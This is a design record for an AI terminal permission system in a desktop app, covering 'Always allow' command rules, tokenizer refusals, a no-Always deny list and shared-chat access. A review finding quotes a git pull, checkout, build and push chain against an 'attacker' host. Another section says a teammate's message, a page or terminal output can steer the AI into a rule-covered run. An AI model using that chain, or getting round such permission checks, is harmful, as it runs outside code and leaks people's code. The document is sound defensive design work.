# Desktop terminal: Always allow for runs (desktop only), then shared chats and heavy jobs

- Date (UTC): 2026-12-01 15:43 (revised after two reviews, product and security, the same day)
- Branch: `feat/terminal-always-shared` holds PR 1 (#918). PR 2 (#919) is `feat/terminal-shared-chats`, stacked on it.
- Status: built; both PRs open, review fixes of 2026-12-02 in (see Result)
- Where: desktop (E), shared, server chat (B). Why: the owner's three decisions of 2026-12-01 about the terminal that
  shipped in 0.32.0 (#847, #850, #894). Code owner: pras. Product owner: Dion.
- Version impact: minor. People get a new choice (Always allow), and shared chats get the terminal. Older apps keep
  working (see Risks).

## Goal

The owner's decisions on 2026-12-01:

1. "항상 허용은 있어야지." `terminal_run` gets Always allow, as in Claude Code and the Claude app.
2. "공유세션은 왜 또 안되니? 메일도 보고 다 보는데." The terminal tools work in shared and project chats, the same way the
   person's own connections do.
3. Phones and the web have no terminal. Heavy jobs such as video rendering should prefer the person's computer when
   their desktop app is on. The server (2 CPUs, no GPU) is the fallback.

These decisions replace two rules of [20261130-desktop-terminal-ai](../../decisions/20261130-desktop-terminal-ai.md):
"No Always" and "only in the person's own private chat". The rules already in force still apply:

- Claude Code is the floor.
- Always allow means done (Rule A).
- Local apps get lean security.
- Fixes cover the general class.

## Scope

- **PR 1: Always allow, desktop only.** Claude Code's prefix rules, kept per person, per computer and per folder
  (subfolders included). Compound commands are split. A short list of commands that never get Always. Claude Code's
  read-only set. Rules live only in the desktop app. Windows asks every time for now.
- **PR 2: shared chats and heavy jobs.** The existing once-per-person notice. One prompt line about heavy jobs. The
  smallest possible files in and out. A "running on <name>'s computer" status that teammates see.
- **Deferred:**
  - routing from a phone or the web to the desktop;
  - device specs in the prompt;
  - scheduled runs;
  - people's own deny or ask rules;
  - a PowerShell tokenizer.

## What Claude Code does (code.claude.com/docs/en/permissions, read 2026-12-01)

- **Rules.** `Bash(npm run build)` matches only that exact line. `Bash(npm run *)` matches every line that starts that
  way. A trailing ` *` also matches the bare command: `ls *` matches `ls`, but not `lsof`. `:*` at the end means the
  same as ` *`. The docs say: put the `*` after the subcommand.
- **Order.** Deny, then ask, then allow. The first match wins, and an allow rule never makes an exception to the other
  two.
- **Compound commands.** Split on `&&`, `||`, `;`, `|`, `|&`, `&` and newlines. Every part must be allowed, by a rule
  or by the read-only set. A deny or ask rule applies inside a subshell, inside `$(…)` and inside loops too. A trailing
  `&&` cannot be parsed, so no rule covers it.
- **"Don't ask again".** Saves one rule per part that needed approval, at most 5, in the form `npm test *`. The option
  is offered only when the rule can show everything it allows.
- **Stripped before matching:**
  - the wrappers `timeout`, `time`, `nice`, `nohup`, `stdbuf`, `command`, `builtin` and `noglob`;
  - bare `xargs` (`xargs` with flags is not stripped);
  - a leading assignment of a known-safe variable. An allow rule never matches past any other assignment.
- **Always asked:** exec wrappers (`watch`, `setsid`, `ionice`, `flock`), `find -exec`, `find -delete` and the like,
  lines that cannot be parsed, and lines over 10,000 characters.
- **Not a boundary.** `/usr/bin/curl`, `sh -c '…'` and `git -C . push` are not matched by a rule for the plain
  command. The docs say plainly that rules are not a security boundary.
- **The read-only set runs without asking inside the working folders:** `ls`, `cat`, `head`, `tail`, `grep`, `wc`,
  `which`, `diff`, `stat`, `du`, `cd`, `pwd`, `echo`, and git's read commands. These still ask: write-capable flags
  with unquoted globs, `ps e`, and writes to `PATH` or `IFS`. `cd` combined with `git` into another folder asks too,
  because git hooks could run.
- **Redirects.** A `>`, `>>` or `2>` target is checked as a file write: it must be inside the working folders, and a
  target starting with `~` or holding a glob asks. A `<` target is checked as a read. `/dev/null` and `2>&1` are free.
  `tee` targets are checked.
- **Where rules live.** Per repository, in `.claude/settings.local.json`. The `/permissions` dialog lists them and
  removes them.

## PR 1: Always allow, on the desktop only

### (a) Scope and storage

- **A rule is `{ pattern, folder }`.** `pattern` uses Claude Code's syntax without the tool name. `folder` is the real
  path (symlinks resolved) of the folder the run starts in. That folder is the chat's project folder on this computer,
  or the home folder for a chat without a project.
- **Subfolders.** A rule covers runs whose resolved working folder is the rule's folder or one under it, as Claude Code
  does with working folders.
- **A rule made in the home folder covers only the home folder itself**, not every folder under it. Without that
  exception, one home-folder rule would cover the whole disk.
- **Where rules are kept.** Rules are kept per person and per computer, only by the desktop app, in
  `<user data>/terminal.json`. `Saved` goes to v: 3 and gains `rules: Record<"<team>/<userId>", Rule[]>`.
- **Which person.** The `userId` is the app's own `me`: the user the team window signed in as (`app-window.ts`, the
  same value `checkBrowserOwner` uses). It is never a value from the call.
- **No server copy.** There is no `revoked`, no `alwaysOk` and no computer id.
- **The team's Always switch and confidential chats.** The server already refuses or allows the call itself.
  - With the team's Always switch off, the server sends `alwaysOff: true`. This narrows only: a forged `false` gives
    nothing the person did not make themselves.
  - With that flag, the bar shows no Always button, and existing rules still do not run without a click.
  - Confidential chats have no terminal at all (unchanged).
- **Seeing and removing rules.**
  - In the app, Settings › Allowed for Trina (the team page inside the desktop app) gets a group, "Terminal on this
    computer". It reads `terminal.rules()` and calls `terminal.removeRule(id)` through the desktop bridge. The bridge
    has no add call.
  - A plain browser has no bridge, so it does not show the group.
  - The pane's menu gets the same list as "Allowed commands".
  - Both lists say: "Rules work only on this computer."

### (b) Matching

New pure module `desktop/src/common/terminal-rules.ts`, run only by the desktop app.

1. **The guard runs first and is unchanged** (`checkCommand`). A line it refuses is never asked and never matched.
2. **Windows: ask every time.** There is no Always and no read-only set. This also covers the `.cmd` and BatBadBut
   argument-quoting problem. The PowerShell tokenizer is deferred.
3. **fish: ask every time.** Rules are matched only when the tab's shell is bash, zsh or sh.
4. **Refused by the tokenizer; the line is asked.** These lines are asked with Run and Don't run only, and no Always:
   - a no-break space, a zero-width character or any other Unicode space or format character outside quotes. Inside
     quotes too, if it is next to an operator;
   - an unquoted `#`. Interactive zsh does not treat it as a comment, so we never do either;
   - `!` unquoted or inside double quotes (history expansion), and `^` anywhere outside quotes (history expansion, and
     zsh's `EXTENDED_GLOB` reads `^a.txt` as "every file but a.txt");
   - any control character: a newline, a carriage return, a tab (the shell reads them as separators or keys);
   - any unquoted `(`, `)`, `{` or `}`. This covers subshells, groups, `$(…)`, `<(…)`, functions and brace expansion;
   - backticks anywhere outside single quotes;
   - a `$` in the command word, or an unquoted glob in the command word;
   - anything else the tokenizer cannot place.
5. **Split, then check each part.** The line is split on `&&`, `||`, `;`, `|`, `|&` and `&`. A trailing operator with
   nothing after it is asked. Every part must be allowed, by a rule for the folder or by the read-only set (d). If one
   part is not allowed, the whole line is asked.
6. **Normalize each part before matching.**
   - Strip Claude Code's wrappers (with their own options) and bare `xargs`.
   - Strip leading assignments of a fixed safe list: `NODE_ENV`, `CI`, `FORCE_COLOR`, `NO_COLOR`, `TZ`, `LANG`,
     `LC_*`, `DEBUG`, `RUST_LOG`, `RUST_BACKTRACE`, `PYTHONUNBUFFERED`, `PORT` and `HOST`.
   - Any other assignment stops a match.
   - The command word is matched as written: `npm *` never matches `/tmp/npm` or `./npm`.
7. **Paths and flags that leave the folder.** In a part that a rule or the read-only set would cover, the line is
   asked when either of these holds:
   - Any argument that names a path resolves outside the working folder. A path-like argument is absolute, starts with
     `~`, contains `..`, or exists relative to the folder. It is resolved with realpath; a symlink on the way is
     refused (asked).
   - Any flag can move the folder: `--prefix`, `-C`, `--cwd`, `--dir`, `--manifest-path`, `--git-dir`,
     `--work-tree`, `--global`, `-g`.
8. **`cd` and redirects.**
   - A `cd` target and every `>`, `>>`, `2>`, `<` and `tee` target are resolved with realpath.
   - A symlink anywhere on the way is asked.
   - A target outside the working folder is asked. `/dev/null` and `n>&m` are free.
   - A later part that runs `git` after a `cd` that changed the folder is asked, as in Claude Code.
9. **The no-Always list (always asked, even when a rule matches).** Claude Code's always-ask set, plus first-run
   installs:
   - `eval`, `exec`, `source`, `.`, and a shell with `-c` (`sh`, `bash`, `zsh`, `fish`);
   - `sudo`, `doas`, `su`, `pkexec`;
   - `watch`, `setsid`, `flock`, `ionice`, `env` followed by a command, `xargs` with flags;
   - `find` with `-exec`, `-execdir`, `-ok`, `-delete`, `-fprint*` or `-files0-from`;
   - `alias`, `unalias`, `export`, `set`, `unset`, `declare`, `typeset`, `readonly`, `shopt`, `setopt`, and assignments
     to `PATH`, `IFS`, `LD_*` or `DYLD_*`;
   - **installs, asked every time on purpose:** `brew install`, `npm i`/`install`/`ci`/`add`, `pnpm add`/`install`,
     `yarn add`/`install`, `bun add`/`install`, `pip`/`pip3 install`, `uv pip install`, `cargo install`,
     `go install`, `gem install`, `apt`/`apt-get`. A first render on a new computer will therefore ask once or twice
     before Always takes over. The help line says so.
10. **Which parts may get a rule ending in ` *`.** There is a fixed allowlist, in one table with a test.
    - The program alone, for example `ffmpeg *`, `ffprobe *`, `magick *`, `make *`.
    - The program with a subcommand, for example `npm run *`, `npm test *`, `npm start *`, `pnpm run *`, `yarn run *`,
      `bun run *`, `bun test *`, `git commit *`, `git add *`, `cargo build *`, `cargo test *`, `cargo check *`,
      `go build *`, `go test *`.
    - **git that reaches another repository (review of #918, 2026-12-02).** `git pull *`, `git checkout *` and
      `npm run *` together ran an attacker's code with no click: `git pull https://attacker/x.git main`, then
      `git checkout FETCH_HEAD`, then `npm run build`. `git push https://attacker/x.git HEAD` sent the code away.
      - `git checkout`, `switch`, `pull`, `push` and every other git subcommand outside the table get the exact line
        only. A ` *` rule kept from an older build does not cover them.
      - Asked every time, with no Always, also as an exact line: an address (`://`, `user@host:`, `host.name:path`,
        `x::…`, a `.git` path, `file:`) in `pull`, `push`, `fetch`, `clone`, `ls-remote`, `remote`, `archive` or
        `request-pull`; a repository that is not a plain remote name (a path, also one inside the folder);
        `FETCH_HEAD`, `ORIG_HEAD` and the other refs of the last fetch or merge, in any git command; `git submodule`
        (it reads addresses from `.gitmodules`).
      - Why this is the safest choice that keeps the intent: commits and adds still run with one rule; pulls, pushes
        and branch changes to the folder's own remote need one press each time, or an exact rule the person saw in
        full.
    - **ffmpeg, ffprobe and magick (review of #918, 2026-12-02).** `ffmpeg *` stays, but these are asked every time
      with no Always: a `\` in a word (filter strings have their own escapes: `movie=\/Users\/…`), `://` anywhere
      (also an output to `http://…`), a protocol or coder name anywhere in a word (`file:`, `pipe:`, `tcp:`, `concat:`,
      `subfile:`, ...), the filters and formats that load a program from a file (`ladspa`, `lv2`, `frei0r`, `zmq`,
      vapoursynth, avisynth), input devices (`-f avfoundation`, `x11grab`, `v4l2`, `pulse`, ...). A path the app cannot resolve counts as outside (asked); only a new file in a folder
      that is there counts as inside.
    - Package runners when the package is already in the folder. `npx`/`bunx <pkg> <subcommand> *`, for example
      `npx remotion render *` or `npx hyperframes render *`, is allowed when `<pkg>` is a plain name and
      `node_modules/.bin/<pkg>` exists under the folder's realpath (so nothing is downloaded). The same holds for
      `pnpm exec`. Otherwise the rule is the exact part.
    - **Exact rules only (no `*`):** `npm exec`, `pnpm exec` (without the local package), `pnpm dlx`, `yarn dlx`,
      `go run`, `cargo run`, `uv run`, `node`, `python`, `python3`, `bun <file>`, `deno run`, `ruby`, `perl`,
      `docker run`, `docker exec`, `devbox run`, `mise exec`, `direnv exec`, and every part not in the table.
    - At most 5 rules per answer, one per part that needed approval, as in Claude Code.
    - A line with any part on the no-Always list or refused by the tokenizer gets no Always button at all.
11. **Pattern semantics.** Claude Code's: `*` matches any text, including spaces. A trailing ` *` that is the only
    `*` also matches the bare command. The space before `*` counts. `:*` at the end means ` *`.

### (c) The run itself (security fixes)

- **One folder per call.** The call's folder is resolved once, with realpath at the start. That value is used for
  matching, for the bar and for the tab's working folder. Nothing is looked up a second time.
- **Tabs are keyed by person.** The key is `team/userId/chat`, not `team/chat`.
- **A change of signed-in person ends tabs.** When `checkBrowserOwner` sees another person or a sign-out for a team,
  every tab of the previous person in that team closes. That includes the person's own tabs, so the AI of the next
  person cannot read them.
- **The person check.** The app compares the call's user with its own `me` for that window. If they differ, the call
  is refused with outcome `refused` and reason `another person`.
- **The done cache.** It is keyed by `team + userId + callId`, not by `callId` alone.
- **Git in AI tabs never runs repository programs for a read.** AI tabs start with `GIT_PAGER=cat`, `PAGER=cat` and
  `GIT_CONFIG_COUNT`/`KEY`/`VALUE` set to `core.fsmonitor=false`, `core.pager=cat` and `diff.external=`. These are
  command-line-level config, so they beat the repository's own.
- **Git reads with filters.** `git diff`, `git show` and `git log -p` count as read-only only when the folder's
  repository config has no `diff.*.textconv` or `filter.*` entry. The app reads that config with plain file reads, not
  by running git. Otherwise the line is asked.
- **The person's own tabs are unchanged.**

### (d) The read-only set (Claude Code's floor)

- **The set:** `ls`, `cat`, `head`, `tail`, `grep`, `wc`, `which`, `diff`, `stat`, `du`, `pwd`, `echo`, `cd`, and
  `git status`, `log`, `diff`, `show`, `branch`, `rev-parse`.
- **The same limits as Claude Code:**
  - every path argument inside the folder, by realpath, with no symlinks on the way;
  - `which -i` and `--read-functions` are asked;
  - unquoted globs on write-capable commands are asked.
- **A part that writes is never covered.** Any redirect other than `/dev/null` or `n>&m`, `tee`, or a write flag
  (`git branch -d`/`-D`/`-m`, `sort -o`, `sed -i`) is asked or must match a rule.
- **Off on Windows and fish.**

### (e) The pane bar

- **Today:** "<App> wants to run", the exact line in mono, "in <folder>", and the buttons Don't run / Run.
- **New:** a third button, **Always allow**. One plain line under the buttons:
  - English: "Won't ask again for commands that start with **ffmpeg** in the folder **Site**." With two or more
    rules: "…that start with **npm run** or **git commit**…".
  - Korean: "**Site** 폴더에서 **ffmpeg**(으)로 시작하는 명령은 다시 묻지 않아요."
  - An exact rule reads: "Won't ask again for this exact command in the folder **Site**."
- A "Details" toggle shows each raw pattern (`ffmpeg *`) and the full folder path in mono.
- **No Always button** for a hard-ask line, on Windows or fish, or with `alwaysOff`. In the hard-ask case one quiet
  line says why ("This kind of command is asked every time.").
- **Click guard.** Clicks are ignored for 1 s after the bar's content changes, so a click meant for the previous
  question never answers a new one.
- **The answer carries what was shown.** It holds the exact pattern list that was on the bar, and the app adds exactly
  that. If it differs from the current offer, the press counts as Don't run and the bar shows the question again.
- **A run that matched a rule** shows no bar. The new AI tab is tagged "by rule" and its tooltip names the rule.
- **Keyboard.** Enter stays Run. Always allow has no key.
- **Text.** All five languages (`desktop/src/common/i18n.ts`), plus `docs/ASKS.md`: `desktop.terminal.run` is updated
  and `desktop.terminal.always` is new.
- **Check:** 1440 and 390 widths, light and dark.

### (f) Audit (server, from what the result reports)

- The `ai.terminal` row stays, with new detail fields:
  - `rule`: the pattern that allowed the run, or missing when the person clicked Run;
  - `ruleFolder`: shortened;
  - `tabBy`: `ai` or `person`, for read and stop.
- When the person pressed Always, one more row: `ai.terminal.rule_added`, with the pattern and folder.
- **Removals.** A rule removed in the pane or through the bridge is queued in the app. It goes once, with the next
  result of that same person, as `ai.terminal.rule_removed`, like the site Always of
  [20261125-one-site-always-desktop-browser](../../decisions/20261125-one-site-always-desktop-browser.md). A sign-out
  drops the queue.
- Admin › Audit shows "Rule" as its own field in the row's details. Output is still never stored.

## PR 2: shared chats and heavy jobs

### (g) Shared, project and side chats

- **Where the tools are offered.** The three tools are offered when the turn comes from the sender's own desktop app
  with terminal v3. That covers shared chats, project-shared chats and a room's side chat. They go in `SHARED_TOOLS`,
  and `SHARED_PROMPT_SECTIONS` gains `terminal`.
- **Still off:** Slack, a guest's own turn, confidential, template and restricted runs, sub-agents and scheduled runs.
- **A turn resumed after a server restart counts as scheduled,** so it has no terminal. Find the restart path in
  `turn.ts` or `runtime.ts` and make `terminalOff` refuse it.
- **Whose computer.** Only ever the sender's own: the server sends the call to the window that sent the turn, and the
  app checks its own `me` (c).
  - Another member's message starts that member's own turn, and shared chats run one turn at a time.
  - A regenerate or retry pressed by B is B's turn: B's window and B's rules, never A's. A test covers it.
- **The notice.** The existing once-per-person notice is reused (`confirmSharedConnection` with `notice: 'terminal'`;
  `OwnService` gains `'terminal'`; the row is `card_always_allow` `seen:terminal:*`). It reads: "Other people in this
  chat can also see what the AI reads from and runs in your terminal.", with Continue. Settings lists it and can reset
  it. Nothing reaches the desktop before the press.
- **Status that teammates see.** While a terminal tool runs, the step everyone in the chat sees reads "Running on
  Dion's computer · npm run build" ("Dion님의 컴퓨터에서 실행 중 · …"). Afterwards it reads "Ran on Dion's computer".
  This uses the shared step view (`sv`). The command is redacted as now.
- **Rule A.** A run that matches the sender's rule goes with no click in a shared chat too. That holds even when a
  teammate's message, a page, a file or the terminal's output steered the AI there. This is the same as the person's
  own connections (`ownAlwaysCovers`) and Aside's Always in shared chats. Nothing is added on top.
  - What limits the damage is the rule's shape (b).
  - What a `package.json` script does is the folder's own: a teammate who can change that file can change what
    `npm run *` runs. The help line says so in plain words.
  - Anything a rule does not cover waits for the sender's click on their own pane, and the bar names the chat.

### (h) What others can see: the honest version

The 11-30 sentence "terminal content never reaches other people" no longer holds in shared chats. This is what
actually happens:

- **What everyone now in the chat can see:**
  - the steps ("Running on <name>'s computer · <command>");
  - the AI's answers, which may quote the output;
  - the sender's **later** answers in the same chat. Shared chats keep one engine session per person
    ([20261123-shared-chat-own-session](../../decisions/20261123-shared-chat-own-session.md)), so output from an
    earlier turn stays in the sender's session, and a later answer can quote it. The notice says "can also see", and
    it means this.
- **What other people's turns never get:**
  - Another member's turn has their own session. It never holds the sender's tool results.
  - The step `detail` holds no output.
  - A test checks both: after A's `terminal_run`, B's turn's prompt and session hold none of the tab's text.
- **People who join later.** What the terminal tools bring in joins the answer's read record as the sender's own
  (`{ type: 'user', id, via: 'terminal' }`, a k group). A resumed session carries the record forward (own-session
  rule). So a person added later, who could not use it, does not see those answers. A test checks this for a later
  answer of A as well.
- **What we do not promise:** that people who were in the chat when the answer came never see output. They do, through
  the answer. Rule A: it is the sender's own output, in a chat the sender chose to use.

### (i) Heavy jobs

- **One prompt line** in the environment section, present only when the terminal tools are offered: "For heavy work
  (rendering video, building, long CPU jobs), prefer the user's computer through the terminal tools, in this chat's
  folder; use the server's own tools when the computer is not available, the user declines, or the run fails."
- **Folder sync: there is none.** Checked on dev at `5b529c65f1`:
  - The desktop app does not sync or mount team or project folders on the computer: no sync client, no WebDAV, FUSE or
    File Provider in `desktop/src` or `desktop/native`.
  - A project gets only a folder *linked* on that computer, which the person picks for the terminal
    ([20261130-desktop-terminal](../../decisions/20261130-desktop-terminal.md)). It holds what the person put there,
    not the team's files.
  - The team-file mounts in `docs/DECISIONS.md` are the server's dev environment, not the desktop.
  - The only ways across today are the browser's `file_upload` temporary files (`desktop/src/common/upload-files.ts`,
    team files to the computer, written with `wx`) and "Find work files on this computer" (`work-files.ts`, files from
    the computer into the team).
- **So the smallest files in and out: one tool, `terminal_files`.**
  - **`in`: team paths, copied to the working folder.**
    - The server checks that the person may read them and sends single-use tickets, as `file_upload` does.
    - Always asked on the pane bar, with no Always: "Copy 3 files to **Site**: a.mp4, logo.png, …".
    - Written with `wx`: never overwrite. A name that is taken gets ` (2)`.
    - Never a dot-path, `node_modules` or `.git` at any depth. Targets are resolved with realpath, and symlinks are
      refused.
    - The size and count caps are those of `file_upload`.
  - **`out`: paths under the working folder, added to this chat's files.**
    - Added through the team page's session (the work-files add path).
    - Asked on the pane bar.
    - Realpath; no symlink out of the folder; never a dot-path, `node_modules` or `.git`; the same caps.
    - In a shared chat the file lands where everyone in the chat sees it. The bar says so.

### (j) Codex and the other engines

The tools are server tools in the turn's tool set, and every engine gets the same set: the Claude Code login engine,
Codex and the API engine. Rules and the bar are in the app, so they do not depend on the engine.

Test: a Codex turn's and an API-engine turn's tool list in a desktop chat holds `terminal_*`, and a rule-matched line
runs with no bar under each.

## Tests

PR 1 unit tests:

- **`tests/unit/e-terminal-rules.test.ts` (new):**
  - the Claude Code pattern table: exact, ` *`, `ls *` against `lsof`, `ls*`, `:*`;
  - compound lines: every part must match, a trailing `&&` asks;
  - characters refused by the tokenizer: `#`, `!` unquoted and inside double quotes, `^`, `( ) { }` anywhere
    unquoted, backticks, control characters (newline, carriage return, tab), NBSP and zero-width characters, `$` in
    the command word;
  - fish and Windows: always asked;
  - wrappers and `xargs`; safe and unsafe environment variables;
  - paths written as `/usr/bin/x` and `./x`;
  - path arguments and flags that leave the folder (`--prefix`, `-C`, `--cwd`, `--manifest-path`, `-g`);
  - `cd` and redirect targets: inside, outside, a symlink, `/dev/null`, `2>&1`, `tee`; `cd x && git …`;
  - the folder scope: a subfolder counts, home covers only itself, symlinked folders are resolved;
  - the no-Always list, installs included;
  - the ` *` allowlist and the exact-only runners;
  - `npx remotion render *` only when `node_modules/.bin/remotion` is in the folder;
  - at most 5 rules;
  - the read-only set and its write exclusions;
  - git reads with `textconv` or `filter` asked.
- **`tests/unit/e-terminal-guard.test.ts`:** unchanged, plus: a line the guard refuses never reaches matching.
- **`tests/unit/e-terminal-store.test.ts` (new):**
  - v2 → v3 keeps the folders;
  - rules are kept per `<team>/<userId>` from the app's `me`;
  - the bridge lists and removes, and has no add;
  - `alwaysOff` narrows;
  - the removal queue goes once, with the same person's result, and a sign-out drops it.
- **`tests/unit/e-terminal-tabs.test.ts` (new):**
  - tabs keyed by person;
  - a change of person closes the previous person's tabs;
  - the call's user differs from `me`: refused;
  - the done cache key;
  - one realpath per call;
  - the AI tab's git environment.
- **`tests/unit/b-terminal-audit.test.ts`:** `rule`, `ruleFolder`, `tabBy`, `rule_added`, `rule_removed`; no output
  anywhere.

PR 2 unit tests:

- **`tests/unit/b-terminal-shared.test.ts` (new):**
  - offered in shared, project and side chats from a v3 window; not from v2; off for Slack, a guest's turn,
    confidential, scheduled, a restart resume and a sub-agent;
  - nothing goes out before the notice; the notice once per person across chats; Settings reset;
  - a regenerate by B runs as B;
  - the "Running on <name>'s computer" step in the others' view;
  - B's turn and session hold none of A's output;
  - no output in step `detail`;
  - the read record `via: 'terminal'` on A's answer and on A's later resumed answer: a person added later does not see
    them.
- **`tests/unit/b-shared-connector-warning.test.ts`:** the terminal notice next to the browser's.
- **`tests/unit/e-terminal-files.test.ts` (new):**
  - `in`: always asked, never overwrites, refuses dot-paths, `node_modules`, `.git`, symlinks and over-cap files;
  - `out`: inside the folder only.
- **`tests/unit/b-terminal-off.test.ts` (new):** `terminalOff` for a guest's turn, a confidential chat, restricted,
  template, Slack, scheduled and resumed turns and older apps; sub-agents never get the tools and their call is refused.
- **Engine parity:** a Codex turn's tool list and enabled tools (`b-terminal-shared.test.ts`), and the tools an
  API-engine turn sends to the model (`b-terminal-api-engine.test.ts`), from the desktop app and from the web.
- **Bridge version:** `tests/unit/e-browser-tools.test.ts` and `tests/unit/windows-cadence.test.ts` follow
  `TERMINAL_BRIDGE_VERSION` 3.

Desktop e2e, `desktop/e2e/terminal-ai.spec.ts` (with `fake-team-server.ts`):

- the Always button and its plain line, and the Details toggle with the pattern;
- the next matching run has no bar and its tab is tagged;
- a non-matching compound line asks;
- removing the rule in the pane, or through the bridge, makes the line ask again;
- the 1 s click guard;
- a change of the signed-in person closes the tabs;
- files `in` asks, and `wx` keeps the old file.

Checks: `bun run typecheck`, `bun run check:prepush`, `bun run check:i18n`, `bun run check:docs`, the full
`tests/unit` and `tests/security`, and the web e2e for Settings and Audit. A fresh Opus security review of each PR
before the batch.

## Steps

1. **PR 1:** (a)–(f). New decision file `docs/decisions/20261201-terminal-always-allow.md`, `changes/terminal-always.md`
   and `docs/ASKS.md`.
2. **PR 2:** (g)–(j). Bump `TERMINAL_BRIDGE_VERSION` to 3. New decision file
   `docs/decisions/20261201-terminal-shared-heavy-jobs.md`, `changes/terminal-shared-chats.md`, and `docs/ASKS.md` (the
   notice; `desktop.terminal.files`). Add one line to `docs/CONNECTIONS.md` "Where the surfaces are": the terminal is
   desktop only and works in shared chats.
3. Both PRs go in one batch to `dev`, as the batch rule says.

## Files this touches (for coordination with pras)

PR 1, desktop and audit:

- `desktop/src/common/terminal-rules.ts` (new)
- `desktop/src/main/terminal.ts`: the v3 store, matching, the Always answer, keys by person, the person check, the
  done cache, one realpath, the git environment, the removal queue
- `desktop/src/common/terminal.ts`: types and `TermState.ask` (the offered rules, the plain line)
- `desktop/src/common/terminal-guard.ts`: no change, unless an export is needed
- `desktop/src/ui/terminal.ts`, `desktop/src/ui/ui.css`: the button, the plain line, Details, the click guard, the tab
  tag, Allowed commands
- `desktop/src/preload/ui.ts`: `term.answer(id, yes, rulesShown?)`, `term.rules()`, `term.removeRule(id)`
- `desktop/src/main/main.ts`: `fromTerm` handlers, and the bridge's `terminal.rules` and `terminal.removeRule`
- `desktop/src/main/app-window.ts`: `checkBrowserOwner` also closes the terminal tabs
- `desktop/src/common/i18n.ts`
- `desktop/e2e/terminal-ai.spec.ts`, `desktop/e2e/fake-team-server.ts`
- `shared/src/api/browser.ts`: the call's `alwaysOff`; the result's `terminal.rule`, `added`, `removed`, `tabBy`
- `shared/src/desktop-bridge.ts`: the bridge's rule list and remove types
- `server/src/chat/terminal-tools.ts`: pass `alwaysOff`; the audit fields and rows
- `web/src/components/settings/AiAllowances.tsx`: "Terminal on this computer", through the bridge
- `web/src/pages/admin/Audit.tsx`
- `web/src/i18n/{en,ko,es,id,ja,zh}.ts`

PR 2, server and desktop:

- `server/src/chat/terminal-tools.ts`: `terminalOff` (shared allowed, restart resume refused), the shared gate, the
  `sv` status
- `server/src/chat/turn.ts`: `confirmSharedTerminal`, `via: 'terminal'` in the read record, no output in `detail`
- `server/src/chat/browser-notice.ts`: `OwnService` gains `'terminal'`
- `server/src/chat/tools.ts`, `server/src/rooms/ai-tools.ts` (`SHARED_TOOLS`)
- `server/src/chat/prompt.ts`: the shared section, the heavy-job line
- `server/src/chat/i18n.ts`: the notice and the "Running on <name>'s computer" step
- `server/src/chat/terminal-files.ts` (new; tickets as in `chat/browser-upload.ts`)
- `shared/src/terminal-tools.ts`: descriptions, and `terminal_files` input
- `shared/src/api/browser.ts`: the `terminal_files` name and outcome
- `shared/src/desktop-bridge.ts`: `TERMINAL_BRIDGE_VERSION = 3`
- `desktop/src/main/terminal.ts`: `terminal_files` in and out, the bar's file question
- `desktop/src/common/upload-files.ts`: reuse only
- `desktop/src/main/work-files.ts`: reuse the add path; touched only if a small export is needed
- `desktop/src/ui/terminal.ts`, `desktop/src/common/i18n.ts`
- `web/src/i18n/*.ts`
- `web/src/lib/browserRelay.ts`: check that the new fields pass through (expected: no change)
- the docs and tests above

Coordinate the order with pras: PR 1 first. Nobody else should edit `desktop/src/main/terminal.ts` while it is open.

## Risks

- **A rule runs code with no click, in any chat, after anyone's words.** This is Rule A, on purpose. The rule's shape,
  the tokenizer refusals, the no-Always list and calls that can only narrow keep it in check.
- **Text matching is not a sandbox.** The Claude Code docs say the same. What a project's scripts do is the project's
  own.
- **Shared chats.** Current members see the output the AI quotes. Section (h) states exactly what they see.
- **Old apps.**
  - A v2 app: private chats as in 0.32.0, without Always, and no terminal in shared chats.
  - A new app with an old server: its rules still match, and the extra result fields are ignored.
  - Store builds still have no terminal.
- **No migration.**

## Owner questions

Only one needs the owner. Everything else is the normal thing, decided above.

1. **Guests and a rule.** In a shared chat where a guest is present, a run that matches the sender's rule goes with no
   click even when the guest's message led to it. That is Rule A, and the person's own connections and Aside work
   that way with guests today. Recommendation: yes, keep it the same. The alternative: in chats with a guest, a rule
   needs a click.

## Result

- **PR 1, #918** (`feat/terminal-always-shared`): (a)–(f) built. Review fixes of 2026-12-02: git that reaches another
  repository (b.10), ffmpeg escapes, addresses and code-loading filters (b.10), control characters and `^` in the
  tokenizer (b.4), a path that cannot be resolved counts as outside, the removal queue dropped on a sign-out or a
  change of person, the person check before every other check, and behaviour tests for tabs per person, the person
  check and the pane-only Always (`tests/unit/e-terminal-tabs.test.ts`).
- **PR 2, #919** (`feat/terminal-shared-chats`): (g)–(j) built, stacked on #918. Review fixes of 2026-12-02: the
  Indonesian "Folder" word, `changes/terminal-shared-chats.md`, the `desktop.terminal.files` entry in `docs/ASKS.md`
  (no Always, a kept exception), and tests for where the tools are off and for Codex.
- Neither PR is merged yet.
